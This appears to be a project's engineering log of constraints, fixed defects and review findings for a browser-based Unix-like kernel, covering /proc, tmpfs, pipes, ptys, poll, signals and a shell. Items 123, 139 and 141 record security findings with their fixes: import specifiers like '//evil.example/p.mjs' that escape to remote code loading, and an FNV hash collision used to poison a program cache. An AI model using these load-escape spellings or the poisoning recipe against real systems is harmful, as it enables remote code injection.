    different answers. Such a file therefore reports **size 0**, which is what Linux's own `/proc`
    does. `fstat` on an open description reports an exact size, because the bytes were snapshotted
    at `open` and that length is stable for the life of the fd — the two calls answer differently
    on purpose. `www/m3.html` proof `proc_files`; `src/kernel/synth.mjs` `#info`.
75. **The kernel's account of a process must be stamped after the program's data, never before.**
    The result row spread a program's return over `pid`, `calls`, `replies` and `errors`, so a
    program returning a field called `pid` relabelled its own row — a `go` dispatched to pid 1 came
    back as pid 2. It is also a forgery surface: those four fields are the kernel's statement about
    a process and a process must not be able to write them. `src/kernel/kernel.mjs`, the `result`
    arm.
76. **The harness is a storage provider, so `scripts/serve.py` must serve byte ranges.**
    `src/kernel/providers.mjs`'s `local` row points at the page's own origin, and before this the
    server answered a ranged request with 200 and the whole file — the `unpkg.com` failure noted in
    `docs/LEARNING-MODE.md` §5, reproduced locally. The capability probe correctly refused to mount
    `/usr` over it. Single ranges only; multipart and unsatisfiable ranges are 416.
    `scripts/check.py`'s recording handler subclasses that one, and the witness counts 206 as
    served — a 206 body is a fragment and is deliberately not byte-compared against disk.

## What M3 left open, on the record

Same three kinds as M2's list above.

77. **STRUCTURAL — a symlink cannot cross a mount. CLOSED; SEE 329.** As M3 left it: a symlink was
    resolved inside the filesystem that held it, so one on the OPFS volume pointing into `/proc`
    resolved against the OPFS volume and reached ENOENT. The walk consults the table once per
    CROSSING, not once per component, because only an absolute symlink target can leave a tree.
    `src/fs/vfs.mjs` hands one back as `CrossMount` and `walkCrossings` re-routes it.
    `SynthFS.lstat` still throws EIO rather than return a LINK node, so a generated filesystem that
    grew a symlink fails loudly instead of half-working — which is why the only mounts that can
    hold one are `/` and `/tmp`.
78. **PERMITTED — `/usr` costs its whole size in memory, and the mount is atomic.** Every object in
    the manifest is read at boot and held; a refusal anywhere refuses the whole mount. That is what
    makes the second negative control possible — "the mount must fail loudly, never silently serve
    an empty `/usr`" — and it is **not** a design for a large read-only volume. A real one wants the
    lazy ranged read `providers.mjs` already implements, a cache, and a description kind that can
    block on it. `src/kernel/providerfs.mjs` says so where the policy is set.
79. **PERMITTED — `/proc/<pid>/cwd` and `/proc/<pid>/fd/<n>` are files, not symlinks.** Linux makes
    both symlinks. They are files holding the facts here because constraint 77 means a generated
    symlink could not be followed, and because an fd on a pipe or a window has no path to point at
    in the first place.
80. **PERMITTED — `/tmp` reuses the VFS, so POSIX semantics have one implementation.**
    `src/kernel/tmpfs.mjs` is a `VFS` instance for the metadata plus a `Map` from inode to bytes,
    and `F_TMP` is a writable synchronous description kind. The size goes through the VFS's own
    `OP.COMMIT` rather than a poke at `inode.size`, so that field keeps one writer. It is bounded
    (64 MiB by default, ENOSPC past it) because a tmpfs with no limit lets one process exhaust the
    renderer's heap and take every other process with it — the same argument as constraint 17's
    process cap. **The sticky bit is stored and not enforced:** the root is 0o1777 as `/tmp` is
    everywhere, and the VFS has no sticky rule, so the mode is honest and the protection is not.
81. **STRUCTURAL — there is no `chdir`, so every process's cwd is `/`.** `src/kernel/table.mjs`
    records that the `cwd` field is M2's and the call that moves it is M3's; M3 made the field
    OBSERVABLE through `/proc/<pid>/cwd` and did not add the call. The field is read live, so a
    `chdir` would be a handler and nothing else — `absoluteOf` in `calls.mjs` already resolves every
    relative path against `p.cwd`.
82. **PERMITTED — a directory cannot be opened without `O_DIRECTORY`, which diverges from Linux.**
    `src/fs/vfs.mjs`'s `openDecision` refuses a directory with EISDIR unless `dirOk` is set, and M3
    made `src/kernel/synth.mjs` match it so this system has one answer to "can a directory be
    opened". On Linux `open(dir, O_RDONLY)` succeeds and `read` on the fd is EISDIR; here the
    refusal moves to `open`. The divergence is the VFS's and predates M3 — the generated filesystems
    followed POSIX until M3 noticed the two disagreeing, with `ls /proc` working without the flag
    and `ls /tmp` not. The stricter rule won because it is the established semantics of a shipped
    milestone, and because a caller that has to remember which mount it is on has no portable `ls`
    at all. Reconciling it with POSIX means changing the VFS and re-verifying M2.
83. **PERMITTED — unlinking an open `/tmp` file frees its bytes, and the description then
    answers ESTALE.** POSIX keeps an unlinked file alive until the last descriptor closes. M2
    decided not to for the OPFS volume and to refuse consistently under one name instead
    (`src/abi.mjs` ESTALE), and the tmpfs matches it — a filesystem that chose differently would
    make the behaviour of an unlinked open file depend on which mount it was on. Reachable in three
    syscalls: open, write, unlink, read. `bench/m3-tmpfs/probe.mjs` asserts all three refusals.
84. **STRUCTURAL — a `..` whose lexically-normalized form lands in another mount is resolved
    lexically.** The mount lookup must normalize to pick a mount — without walking the tree there
    is no way to know which subtree a `..` lands in — so `stat("/nonexistent/../tmp")` SUCCEEDS,
    while `stat("/nonexistent/../")` correctly answers ENOENT because it stays on the root volume
    and the VFS walks it per component. The root mount is handed the path with `..` intact for
    exactly that reason (`src/kernel/calls.mjs` `resolveMount`); every other mount has no symlinks,
    so the lexical answer is the right one there. Same family as constraint 77.
    `bench/m3-fs/program.mjs` `regress` asserts both halves.
85. **DEFECT — the mountpoints have no backing directory, so `ls /` does not show them.**
    `/proc`, `/dev`, `/tmp` and `/usr` exist in the mount table and not in the root volume's
    directory, so a `readdir` of `/` lists neither. Every path INTO them resolves, because the
    mount table is consulted before the walk. Fixing it means either creating the directories on
    the volume at boot — which a read-only mount cannot do — or having `readdir` splice in the
    mountpoints rooted one level below the directory being read. The second is right and is not
    done.

## What M4's prerequisite experiment measured

Chrome 157.0.8103.52 / macOS 26.7.2 / Apple M2 Pro. `bench/m4-intr/probe.py`.

86. **`Atomics.notify` CANNOT interrupt a thread inside a synchronous OPFS read.** Measured: the
    notify woke **0 workers** while the target was inside a chunked `read()` loop, against a
    baseline where the same notify woke 1 worker parked in `Atomics.wait` with a 0.15 ms wake
    latency. A thread inside a synchronous call is not in `Atomics.wait`, so there is nothing to
    wake. The flag is latched and observed only at the next point the thread chooses to look, which
    in the chunked loop was the next chunk boundary.
87. **`read()` is nevertheless INTR-capable as `docs/ABI.md` documents, because of where the
    handles live.** Since M0b the sync access handles are in the kernel's IO worker (constraints
    58–59), so the calling process parks in `Atomics.wait` and is fully interruptible: the kernel
    replies `ST_INTR` and drops the late answer by CALLID. The IO worker's read runs to completion
    and its result is discarded. **The delay a signal waits for is the chunk in flight, measured at
    10 µs p99** for the ABI's 64 KiB `MAX_INLINE` cap (0.005 ms median). So the cost of Ctrl-C
    during a file read is bounded by one chunk.
88. **A blocking call MUST park in `Atomics.wait`, never inside a synchronous call.** The direct
    consequence of 86 for M4: a pipe read with no data cannot be served by anything that blocks the
    thread, because such a call cannot be interrupted at all and Ctrl-C on `sleep 100 | cat` is one
    of M4's own proofs. It must park on the process's SEQ word and be woken by the kernel.
89. **The IO worker MUST keep its reads chunked at `MAX_INLINE`.** One unchunked 16 MiB read blocks
    it for **2.67 ms p99** (1.7 ms median), and every other process's signal waits for it — the same
    head-of-line argument as constraint 58's `fsync`, at a different scale. Measured per size:
    64 KiB 0.005 ms median / 0.010 p99; 1 MiB 0.040 / 0.140; 16 MiB 1.725 / 2.910.

## What M4 found in the code it built on

90. **DEFECT (fixed) — `spawn` assigned `ppid` nowhere, so three mechanisms were unreachable.**
    `src/kernel/table.mjs` initialised it to 0 and nothing ever wrote it, so `waitpid` could only
    ever return `-ECHILD`, `parkParent` and teardown's parent-wake had no live caller, and
    `setpgid`'s "or your child" clause could never be true. Nothing inherited `pgid` or `sid`
    either, so every process was its own group and `kill(-pgid)` could not reach a pipeline. A
    child now inherits ppid, pgid, sid, cwd and credentials from its parent; a page-spawned process
    still has none, which is right for a process the supervisor started.
91. **DEFECT (fixed) — teardown's parent-wake replied without removing the child from the live
    set.** The `reapForParent` path removed it; teardown's did not. So a parent waiting on two
    children was answered with the FIRST child's pid twice and never saw the second. Both paths now
    go through one `detachChild`. The defect was unreachable until constraint 90 was fixed.
92. **DEFECT (fixed) — a pipe's open-end counts were raised per HOLDER and dropped per
    DESCRIPTION.** `KIND_OPS.close` fires once, when the last reference to a description goes, but
    the counts were incremented once per process that inherited it. A pipeline therefore left
    `writers` at 1 after its only writer had exited, and the reader parked on an EOF that could
    never arrive — with no error anywhere, because a parked reader is a legitimate state. POSIX's
    rule is about file DESCRIPTIONS: a pipe has exactly one read description and one write
    description, and `dup`, `dup2` and spawn-inheritance only add references, so each end is 0 or 1.
93. **DEFECT (fixed) — a file description must not carry the slot of the process that created
    it.** The pipe descriptions recorded their creator so the pipe could reply to a parked call.
    But a description is SHARED — `dup` aliases it and a spawned child inherits it — so the child's
    read parked a record against its parent and replied to the parent. The ops rows are handed the
    calling process on every call, which is the only correct answer.
94. **A process starts with fd 0 free, so `pipe2` can return fd 0 as the read end.** `spawn`
    installs the sink on 1 and 2 and leaves 0 unopened so a `read(0)` is EBADF rather than a silent
    zero, and `fds.add` hands out the lowest free fd. Measured: a stage dup'd fd 0 onto fd 0 and
    then closed it as "the pipe fd". **A process building a pipeline MUST open its own stdin
    first.**
95. **The per-fd in-flight budget is RELEASED when a call parks, not held for its duration.** A
    parked pipe read would hold a slot indefinitely. What bounds parked records instead is the
    process table: one futex word and one outstanding call per process, so a pipe holds at most one
    record per process and processes are capped by constraint 17. Holding the charge would make the
    65th blocking reader on a shared pipe get ENOBUFS, an undocumented contract.
96. **A parked call is signalled by returning `null` from an ops row, and `null` MUST be tested
    before any numeric use.** `null >= 0` is true and `null | 0` is 0, so a parked read left to
    fall through answered the caller 0 — which on a pipe means EOF.
97. **DEFECT (fixed) — `detachChild` before `scheduleFree` made a process slot unreclaimable.**
    `scheduleFree`'s timer freed the slot only `if (table.byPid.get(slot.pid) === slot)`, and
    `detachChild` had just removed that entry — so `table.free` never ran, `slots[index]` stayed
    non-null forever and the SAB, ctl and worker were never released. After `PROC_CAP` such
    children every `spawn` returns `-EAGAIN` permanently, reached by a parent parked in `waitpid`
    while its child exits. The free is now keyed on slot identity in the allocation array.
98. **DEFECT (fixed) — a fatal SIGPIPE answered the call, and the pipe then answered it again.**
    `#epipe` raised the signal and returned `-EPIPE`; a SIG_DFL SIGPIPE reaps the slot, so
    teardown's `answerInflight` had already replied. The second `reply()` drove the `G_INFLIGHT`
    depth gauge negative, indexed `depthAll[bucket]` with a negative bucket, and double-counted
    `replies` and `errors`, breaking the issued == replied identity the `syscall` check asserts. The
    parked path had the same bug with a weaker guard — it tested `ctl`, which `table.free` nulls two
    seconds later, instead of the sequence. **The host probe could not see either, because its fake
    `raise` did not reap.**

    **A double errs in two directions and only one of them is loud.** A double that is harsher than
    the thing it stands for finds a defect; a double that is gentler hides one. The gentler error is
    the one to hunt for, because its symptom is a passing run.

    `bench/m33-fb/probe.mjs` is the gentler case, measured: single-threaded, it throws on any parked
    call and was written assuming `clock_nanosleep` was the only one `src/bin/fbtest.mjs` makes, so
    when that program grew a poll-driven hold the hold was never exercised there at all, and 73
    clauses were green over a path that had not run. **A double that cannot park cannot stand in for
    a kernel that can**, and this file's own `raise`-that-did-not-reap above is the same shape
    reached by a different mechanism.

    **A double is gentle in as many directions as it has shortcuts, and fixing the one that was
    found does not make it harsh.** The same probe was hardened against the parking gentleness above
    and was still gentler in a second, unrelated dimension: it answers `poll` synchronously, so it
    could not discover that a real caller — `www/m33.html`'s accounting phases — reads a program's
    account from its exit, and a program that holds its window until a ceiling never reaches one.
    That cost a BROKEN `m33` at 61.23 s, with the kernel naming the hold as pid 3
    `inflight: "poll"`. So a fix to a double closes one axis and the next caller finds the next.

    The harsher case is `bench/m35-touch/probe.mjs`, whose `FakeEl` stands in for a DOM node
    synchronously and so cannot run a `setTimeout` at all. It reddened every clause for a long press
    because `TouchTrack.end` read only the mark the timer leaves, which made a hold a right press
    only when a timer had been given its chance — and a real browser holding 540 ms always gives it
    one, so no browser could have shown this. Constraint 374 carries the fix and why `tick` is
    therefore an optimisation. **A harsher double is the only kind that reports a defect the
    artifact's own medium conceals**, which is why the gentleness above is worth hunting and this
    is not worth softening.
99. **DEFECT (fixed) — `getpgid` ignored its argument and returned the caller's group**, so a shell
    could not ask which group it had just put a pipeline into. Latent until constraint 90: with no
    pgid inheritance every process was its own group.
100. **An fd ceiling is load-bearing, not tidiness.** `OPEN_MAX` is 1024. The fd table is a plain
    array indexed by fd, so a `dup2` or a `spawn` file action naming fd 2^30 grew it to a billion
    entries — and `spawn`'s inheritance loop and `teardown`'s fd sweep both walk `fds.length` ON
    The kernel thread, which constraint 56 gives 200 ms before every parked process declares the
    kernel dead. Enforced in `FileTable.add` and `.set`, in `dup2`, and in `decodeSpawnRequest`.
    `pipe2`'s own `if (rfd < 0)` guards were dead branches until this existed.
101. **DEFECT (fixed) — a faulting process became a ZOMBIE without `recordExit` or teardown.**
    `exitKind` stayed -1 and `packStatus(-1, 0)` gave a parent's `waitpid` a status meaning neither
    exited nor killed; teardown never ran, so the faulted process kept its fds open and a pipeline
    peer parked on an EOF that could never arrive. It now goes through `reap` with SIGABRT.
102. **DEFECT (fixed) — an interrupted `spawn` left an orphan child running.** `later`'s seq guard
    drops the answer when the caller has moved on, so the child was created, armed to run, and its
    pid returned to nobody. It is now reaped where it is still the kernel's to undo.

## What M4b built, and what it found

103. **DEFECT (fixed) — teardown decremented an fd refcount once per description, not per fd.**
    The dedup LEAKED a reference: `FileTable.add`, `.set` and `dup2` all raise `refs` once per fd
    and `FileTable.close` lowers it once per fd, so a process holding one description on two fds
    left `refs` at 1 forever. Harmless until M4b, because the only shared description was the sink.
    With a pty slave on fd 0 and fd 1 — what a terminal stage holds — the slave end never closed,
    `slaves` never reached 0, and the master's reader parked on an EOF that could never arrive, with
    no error anywhere.
104. **A pty's two ends are two description kinds, because the directions are not symmetric.**
    `write(master)` is INPUT and runs the line discipline; `write(slave)` is OUTPUT and goes
    straight to the master's queue. `read(slave)` takes processed input, in canonical mode only
    whole lines; `read(master)` takes the program's output plus the echo.
105. **The line discipline's ORDER is load-bearing: signals, then editing, then echo, then
    buffering.** A signal character echoed before it was recognised leaves a stray `^C` in the
    output; one buffered first is delivered to the program as data. `bench/m4b-pty/probe.mjs`
    demonstrates both mutations failing.
106. **`ICANON` and `ECHO` semantics are specified in NO authored document.** `MILESTONES.md` M4
    specifies one behaviour: ISIG with VINTR must raise SIGINT on the foreground group even when
    the UI is wedged. Everything else — line buffering, ERASE, KILL, VEOF, CR LF echo, the
    destructive backspace-space-backspace — is POSIX's default taken as an assumption, and
    `src/kernel/pty.mjs` says so where it is implemented. `docs/ABI.md` additionally requires
    `VMIN` and `VTIME` in the struct; they are carried and **no behaviour reads them**.
107. **A pty with no foreground group DROPS a signal rather than broadcasting it.** `fgPgid` 0
    means "nobody"; delivering Ctrl-C to every process when the terminal has no foreground group is
    a keystroke killing the system.
108. **`ioctl` implements exactly two requests**, `TIOCGPGRP` and `TIOCSPGRP`, and answers -EINVAL
    for the rest. POSIX carries `tcgetpgrp`/`tcsetpgrp` through `ioctl`. A `TIOCSPGRP` naming a
    group that does not exist is ESRCH, and one in another session is EPERM — otherwise a process
    could aim a terminal's Ctrl-C across a session boundary.
109. **`poll` is required by constraint 42 and is absent from `MILESTONES.md` M4's build list.**
    M4b implements it because one terminal plus a pipe cannot otherwise wake a process with one
    futex word. Parked polls live in ONE list, re-evaluated from `reply` because that is the single
    funnel every state change passes through, so a new pollable kind cannot forget to notify. The
    list holds at most one entry per process, so the sweep is O(processes polling).
110. **A `poll` that times out must publish its `revents` before answering**, which is why it has
    its own timer rather than `setTimer`'s: `setTimer` replies 0 itself, and only the poll handler
    knows the record layout.
111. **`SIGWINCH` is raised only when the size actually CHANGED.** A spurious SIGWINCH makes every
    full-screen program redraw.
112. **One ring implementation, `src/fs/ring.mjs`.** Four hand-written rings is four places for the
    wrap to be wrong — a push that straddles the end of the buffer is two copies, and the second is
    the one a hand-written ring forgets. Pure, so `fsfuzz.py` lints it.
113. **A resource and its accounting are acquired in the order that cannot leak.** `dup` raised the
    description's refcount and THEN asked for an fd, so a table at `OPEN_MAX` answered -EMFILE with
    the count permanently one high, and a kind's `close` op never fired. A pipe whose writer count
    never drops leaves its reader parked on an EOF that cannot arrive. The same shape in `open`'s
    async arm leaked an OPFS **sync access handle**, an exclusive lock per file: a retryable errno
    made one file unopenable by any process for the lifetime of the page. Take the slot first, then
    the reference; release the host resource on every arm that can still fail.
114. **A handler's own side effect may answer its call, and the second reply must be dropped at the
    funnel.** A fresh pty's foreground group is its OPENER's, so a resize issued before a shell has
    moved it raises SIGWINCH on the process making the call: `raiseOne` interrupts the in-flight
    call and `finish` then replied to the handler's return as well — two SEQ bumps and two
    `G_INFLIGHT` decrements for one call, which breaks the issued == replied identity
    `check_syscall` asserts. The guard is in `finish`, which all three dispatchers and `later`
    return through. The drop is COUNTED (`answeredDuringCall`) rather than silent.
115. **Readiness that changes without a `reply` must wake parked polls explicitly.** Teardown is
    the one path that moves readiness and does not reply — its only `reply` runs BEFORE the fd sweep
    that drops a pipe's `writers` or a pty's `slaves` to 0. A peer parked in `poll` over a dying
    process's pipe waited out its own timeout, or waited forever where it had asked to block. The
    sweep now wakes polls after `pollForget`.
116. **A negative `poll` timeout is INFINITE.** `poll(NULL, 0, -1)` was answered 0 immediately,
    which is a busy-wait where the caller asked to block. It parks with an empty set instead.
117. **"Parked" is not a state name.** `/proc/<pid>/status`'s `state` is `running` for every process
    that is not a zombie, so two checks asserting a process was blocked in `read` and in `poll`
    were asserting only that it had not exited — and sampled it immediately after the write that
    was meant to park it. Parked is TWO facts: a call outstanding (`calls` one ahead of `replies`)
    and WHICH call. The syscall number is published in `status` for that reason.
118. **An iteration cap is not a wait.** The stage behind Ctrl-C reaching a process spinning in a
    compute loop spun for 200,000 iterations and then exited normally, beating the orchestrator's
    keystroke about 1 run in 4 with `killed: false, code: 0`. A process that must be alive when an
    event arrives is bounded by wall clock, and the ceiling is the error path: returning at all is
    the failure, so it names itself in the exit code.
119. **A fix in a module is unverified until the path a user reaches calls it.** `Pty.writable`
    answered POLLOUT correctly from the day it was written and `pollOne` still carried an
    unconditional `revents |= POLLOUT`, so the kernel's `poll` kept telling a slave with a full
    16 KiB output ring that it could write. A mechanism with a TEST caller and no production caller
    looks verified.
120. **`d.get(a) == d.get(b)` passes when both are absent**, because `None == None`. Two clauses in
    `check_m4b` compared a measured errno to the constant it should equal, with both travelling in
    the same evidence object, so one typo in the page would have removed both halves and left the
    clause green. A comparison between two fields read out of a reported object asserts presence
    first.
121. **A bench page that boots a kernel per proof should shut each one down, not just terminate
    it** — and doing so did NOT fix the flake it was reached for. `worker.terminate()` orphans every
    process worker the kernel created. So the kernel answers a `shutdown` message by reaping every
    live slot through the path `end-process` already uses, and the page waits for the
    acknowledgement before it terminates.
    **It is not the cause of the flake.** `www/m4b.html` reports BROKEN with a page-level
    `timed out waiting for spawned` about 1 run in 12, unchanged by the sweep: 11 of 12 with it,
    11 of 12 without it, and 11 of 12 at 11 proofs rather than 13 — so it is not the proof count
    either. Measured with `scripts/check.py --only m4b` in loops of 12, Chrome killed and 1 s given
    to exit between runs. The cause is not identified. It fails closed.
122. **A proof whose failure mode is a HANG reports nothing.** The fd-table proof asks through
    `poll` with a deadline and not through `read`, because a leaked description reference leaves
    the reader with no EOF to see — a `read` would park forever, ending the check as BROKEN with
    no expectations, indistinguishable from a harness fault. Where an infinite park is the only
    way to assert the thing, the ORCHESTRATOR owns the deadline: it waits a bounded number of
    rounds, kills the stage, and reports `wokenByTeardown: false`.

## M5 — the shell and ten programs

123. **A process-supplied path reached `fetch`.** Until M5, `SYS_spawn` resolved its caller's path
    with `new URL(path, self.location.href)` and fetched it — and `new URL` IGNORES the base for a
    string carrying a scheme, so `spawn("https://elsewhere/x.mjs")` from any unprivileged process
    made the kernel issue a request from the browser's network position and EVALUATE the reply as a
    program: both the SSRF primitive `src/kernel/providers.mjs` is written to deny and arbitrary
    remote code load, in the one call that creates processes. Closed by `src/kernel/exec.mjs`: a
    program path is resolved through the mount table and the bytes come from the mount. The page's
    own `t: "spawn"` keeps its URL, because the page is the supervisor. Asserted by `www/m5.html`'s
    `no_url` section over six spellings, including `/src/bin/true.mjs` — a real file on the server
    that is NOT in this system's filesystem, so a kernel that still reached the network would spawn
    that one and nothing else.
124. **`/usr/bin` is rows in a manifest, not a special case.** `src/kernel/providerfs.mjs`'s
    committed table gained eleven rows and nothing else changed: the mount name has no extension
    and the provider path does, so `/usr/bin/ls` is a program and `src/bin/ls.mjs` is the file.
125. **A program's only linkable import is an ABSOLUTE specifier.** A program image is a Blob URL
    with an opaque path, so a RELATIVE specifier inside it has no base to resolve against.
    `bench/m4-fs/program.mjs` imported `"../../src/abi.mjs"`, which the page's URL-based loader
    resolves and the filesystem loader cannot: the blob's import failed INSIDE the child, so every
    stage of M4's pipelines faulted with SIGABRT, `/proc` said `never issued a syscall`, and 23
    expectations in an already-proved milestone went red with nothing anywhere naming a specifier.
    `linkProgram` now REFUSES such a program with -ENOEXEC and a note carrying the specifier.
126. **The exec loader's buffer is shared, so its reads are serialized.** A durable-volume program
    is read through `Store.readFd` into ONE kernel-owned SAB registered with the IO worker under a
    negative view id. Two processes calling `SYS_spawn` in the same tick are two `later()` bodies
    that interleave at every await, and both would read into offset 0: each would assemble a
    mixture of the two programs and fail as a syntax error naming a line in neither file. A promise
    chain in `makeExec` is the whole fix; the view id is negative so it cannot collide with a pid.
127. **The image cache is content-addressed.** Keyed on FNV-1a of the bytes plus the length, never
    on the path: a path key serves a stale image after the file behind it changes, which is what a
    shell writing a program and then running it does.
128. **`cd` needed a syscall; `getcwd` did not.** `slot.cwd` has existed since M2, was inherited at
    spawn and was otherwise immovable. `SYS_chdir` is 47, appended. There is deliberately no
    `getcwd`: `/proc/<pid>/cwd` already publishes the answer, and `src/bin/sh.mjs` reads it that
    way. The stored value is LEXICALLY normalized (`cd -L`).
129. **The exec check runs inside the filesystem that owns the file.** `openDecision` gained
    `wantX` rather than the loader reading `mode & 0o111` itself, because `src/fs/vfs.mjs`'s `#may`
    is the only thing that knows root ignores read and write but still needs an execute bit. The
    generated filesystems check ANY execute bit, and that is stated where it happens: their nodes
    own no uid or gid worth consulting.
130. **A shell must not die of the keystroke it forwards.** While the shell waits for a line the
    terminal's foreground group is the shell's own, so Ctrl-C at a prompt is delivered to it and at
    SIG_DFL it is fatal — measured, the shell was reaped with `killed: true, code: 2` and the
    session ended on the first Ctrl-C. `SYS_sigaction` had existed since M1 with no caller anywhere.
    The shell sets SIGINT to SIG_HANDLE and SIGQUIT/SIGTSTP to SIG_IGN. Dispositions are per
    process and are not inherited through `spawn`, so a foreground pipeline still dies of Ctrl-C.
131. **One signal costs TWO `-EINTR`s on this ABI.** `docs/ABI.md` decision 1 has the kernel do
    both halves of delivery: it sets the SIGPEND bit AND interrupts the call in flight. So a Ctrl-C
    at a prompt interrupts the parked `read` and leaves the bit pending, so the libos's entry check
    interrupts the NEXT call too. Measured: without a retry, Ctrl-C printed no new prompt at all
    while the shell was demonstrably alive and still read the next line. `src/bin/sh.mjs` retries
    the prompt write once, and ONE retry is exactly enough because the entry check clears the bits
    it reports. **The kernel was not changed instead**: clearing the bit when the kernel interrupts
    an in-flight call moves a delivery rule that 332 existing expectations rest on, and
    `drainSignals`'s `onsignal(bits)` hook would stop seeing a signal that reached a parked process.
132. **A shell prompts only when somebody is there to read it.** A shell whose stdin is a pipe or a
    file is running a SCRIPT: measured, `cd /usr/bin` then `pwd` down a pipe answered
    `~$ /usr/bin\n/usr/bin$ ` and every proof that compared output failed on the decoration.
    `isatty(0)` is `tty_get` answering ENOTTY, asked once at startup.
133. **A pipeline missing its last stage used to RUN as its first.** `../webxp`'s parser carried a
    comment claiming `ls |` was caught — it was not: the trailing empty stage is dropped before the
    sweep that looks for one, so `stages` held only `ls` and the line ran. Caught by
    `bench/m5-sh/probe.mjs` on its first run and fixed with an `awaitingStage` flag.
134. **A filter must stream, or a pipeline with no end hangs.** `grep` was written with
    `slurpText`, which waits for EOF — so `yes | grep y | head -1` would never print.
    `src/libos/std.mjs` `eachLine` carries the buffering and `grep` stops reading on `-l`'s first
    hit, which is also what lets the writer upstream see EPIPE. `cat` and `head` copy in pieces.
135. **`f | g` with a builtin on either side is REFUSED, not deadlocked.** Constraint 20a's
    casualty: with no `fork` one Worker cannot be two stages, and running them in sequence hangs
    the moment the first fills the 64 KiB pipe buffer. The refusal names the stage and the reason.
136. **A negative control must subvert the SUBJECT, not the harness.** `spawn_self` returning the
    caller's pid made EVERY section red — 7 of 8 — because the page's orchestrator spawns the shell
    through the same call, so no shell ran at all and the control was satisfied by any failure. It
    is now gated on `caller.ppid` being non-zero, and placed AFTER the program loader so every
    refusal still refuses. Measured: 16 red, 18 intact.
137. **A section written with a program in it cannot be in a control's HELD set.** The builtins
    proof is deliberately program-free — `$$` is observed by `cd /proc/$$` and `$?` by the shell's
    own exit status — because a `$$` proved with `echo $$` would have gone red under `spawn_self`
    and taken the control's specificity with it.
138. **Recorded limitations of M5, sorted.**
    *Permitted by decision:* no `&&`, `||`, `;`, subshells, functions, command substitution or
    arithmetic — one pipeline per line, and `&&` and `;` are REFUSED rather than read as words
    because `mkdir d && echo x` made four directories in the predecessor and reported success.
    `grep`'s pattern is a fixed string unless `-E`, because POSIX BRE is not JavaScript's syntax.
    `ps` shows every process rather than POSIX's same-controlling-terminal set: there is one
    session today, so the filter would be a no-op that reads as a feature.
    *Structural:* `$VAR` holding `a b` is ONE argument — there is no `IFS` and no word splitting.
    `ls -l` prints no timestamp: the VFS keeps nanosecond times and there is no `strftime` here.
    A program on the durable volume larger than 1 MiB is -EFBIG (`PROGRAM_MAX`).
    *Defect, unfixed:* none known at the close of M5.

## M5's adversarial review — what two critics found, and what it cost

Each entry is a finding verified against the code before it was acted on. Two critics were given
the artifact and the acceptance criteria and never the author's conclusion, as
`~/.claude/rules/adversarial-review.md` requires.

139. **The fix had moved the hole, not closed it.** Constraint 123 was true and not enough: the
    loader rewrote any `/…`-shaped *import specifier* through `new URL(specifier, base)`, and
    `new URL` resolves a scheme-relative specifier OFF-ORIGIN. Measured against
    `http://localhost:8000/www/m5.html`: `"//evil.example/p.mjs"` → `http://evil.example/p.mjs`,
    `"/\evil.example/p.mjs"` → the same (a backslash is a slash to the URL parser), `"///x"` →
    `http://x/`, and `"/admin/whatever"` → an arbitrary GET on the page's own origin. A bare
    `https://elsewhere/q.mjs` was not matched at all and travelled into the Blob verbatim. Four
    syscalls from any process — write a program to `/tmp` whose text says
    `import "//elsewhere/p.mjs"`, chmod it, spawn it — and the CHILD's module loader fetched and
    evaluated remote code while **the kernel's own accounting stayed at zero loads**. COEP does not
    stop it: a module script is fetched in CORS mode, so `Access-Control-Allow-Origin: *` satisfies
    CORP. Deleting `fetch` in M6 does not stop it either — static `import` is the module loader.
    **Closed by an ALLOWLIST of exact literal specifiers** (`PROGRAM_IMPORTS`), compared by
    equality, so no process-controlled string reaches `new URL` at all. `www/m5.html`'s `no_url`
    section asserts both halves over seven programs, with `/src/abi.mjs` as the positive control.
    **What remains open:** a dynamic `import(expr)` whose argument is computed at run time cannot
    be caught by reading the text. The answer is a Content-Security-Policy — M6 owns it, and it is
    the second half of constraint 41.
140. **A four-line program panicked the whole kernel.** `src/libos/process.mjs`'s `self.onerror`
    reported the fault and did not CANCEL the event, so the runtime re-fired it at the `Worker`
    object in the parent — where the kernel's `worker.onerror` called `panic`, which tells every
    live process the kernel is dead. A program containing `setTimeout(() => { throw 0 })` therefore
    stopped the system. Fixed in both halves: the libos returns true to cancel, and a process
    worker's error is reported as that process's fault and reaped as one.
141. **The image cache was unbounded and collidable, and the two needed different fixes.**
    *Unbounded:* `PROGRAM_MAX` caps one image and nothing capped their number, so a process looping
    over "write a 1 MiB program with one byte varied, spawn it" retained a Blob and a blob URL per
    turn — ~1 GiB after a thousand. Now bounded at `IMAGE_CACHE_BYTES` (8 MiB, ~47x all of
    `/usr/bin`) with eviction oldest-first and `revokeObjectURL`, never evicting the entry the
    current load just made.
    *Collidable:* FNV-1a-32 collides on demand — a meet-in-the-middle over four tail bytes, and the
    critic produced a 38-byte file matching a real program's hash and length. The dangerous
    direction is POISONING: an unprivileged process execs its forgery once and a LATER `spawn` of
    the real program, from any process including a root shell, runs the attacker's bytes with the
    mount, the permission check and the read all behaving correctly. A hit is now confirmed by
    Comparing the bytes. `bench/m5-exec/controls.py` carries both halves as a two-stage control:
    collapsing the key to a constant must move NOTHING, and collapsing it *and* removing the
    comparison must move 17.
142. **`exec` could splice two generations, and closing its description could publish another
    process's un-fsynced bytes.** `readFd` takes the inode's lock per call, so a two-chunk program
    read interleaved by another process's `fsync` of the same file produced chunk 0 from generation
    *n* and chunk 1 from *n+1* — a module that exists in no file, then hashed, cached and run.
    Linux cannot reach this: the image is pinned and a write to a running executable is ETXTBSY.
    The whole read now runs inside one `withInode`, through `readHeld`. And `closeFd` runs
    `commit(d)` on any non-read-only description, where `commitOnce` with nothing staged publishes
    the blob's PHYSICAL extent whenever it exceeds the metadata's size — exactly where another
    description's outstanding append lives, so `spawn`, a read, could publish a generation and
    append a journal record for a writer that never called `fsync`. exec now gives back only what
    `openFd` took: `release(ino)` under the inode's lock, never `closeFd`.
143. **A quoted redirection target was still expanded, and `> '*'` truncated an unrelated file.**
    `parse` kept only the target token's TEXT, so the shell rebuilt it as an unquoted word: `echo
    hi > '*'` globbed, matched `notes.txt`, and opened it `O_TRUNC`. `parse` now keeps the whole
    token.
144. **Quoting was tracked per WORD, so `echo "$HOME"` printed `$HOME`.** One quoted character
    suppressed every expansion across the word — measured: `ls "no"*` did not glob either — while
    this file and `shlex.mjs`'s own header both claimed the opposite. A word is now a list of spans,
    each recording `bare` / `single` / `double`: variables expand in bare and double spans, globs
    are live only in bare ones, and nothing expands in single ones. It also fixed 143's root cause
    and made `magic` honest — a `*` that arrived from a variable's value is not re-read as a
    pattern.
